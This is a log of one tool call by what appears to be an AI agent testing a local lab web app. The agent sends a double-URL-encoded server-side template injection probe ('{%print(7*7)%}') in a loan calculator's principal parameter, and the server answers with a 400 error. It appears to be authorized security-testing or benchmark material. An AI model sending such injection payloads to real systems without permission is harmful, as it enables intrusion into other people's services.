# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-20
- **Identifier**: n3_double_encode_test
- **Call ID**: 3JDZ0bmpuafpya86GinLMiW3LxY

## Parameters

Parameter generation took **3.33s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "n3_double_encode_test",
  "params": {
    "https": "auto",
    "keyword": "loan_principal",
    "method": "GET",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  }
}
```

<|TOOL_PARAM_packet_GRLVz|>
GET /total_loan_payments?principal=%257b%2525print(7*7)%2525%257d&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI

<|TOOL_PARAM_packet_END_GRLVz|>
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: loan_principal
method: GET
packet: |
    GET /total_loan_payments?principal=%257b%2525print(7*7)%2525%257d&payment=212.47&term=60 HTTP/1.1
    Host: 127.0.0.1:32848
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32848/total_loan_payments?principal=%257b%2525print(7*7)%2525%257d&payment=212.47&term=60 (https=false)
[info] request packet (324 bytes):
GET /total_loan_payments?principal=%257b%2525print(7*7)%2525%257d&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 100ns, connect: 246.04µs, server: 9.362329ms, total: 10.069138ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] request packet [size:324] saved to /home/djx/yakit-projects/temp/http-request-3625825678.txt
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-4029366160.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 07:16:41 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Type: text/html; charset=utf-8
  10 | Content-Length: 48
  11 | 
  12 > Computed `loan_principal` value is not a number.
                  ^~~~~~~~~~~~~~~                      

``````````

## STDERR

(empty)
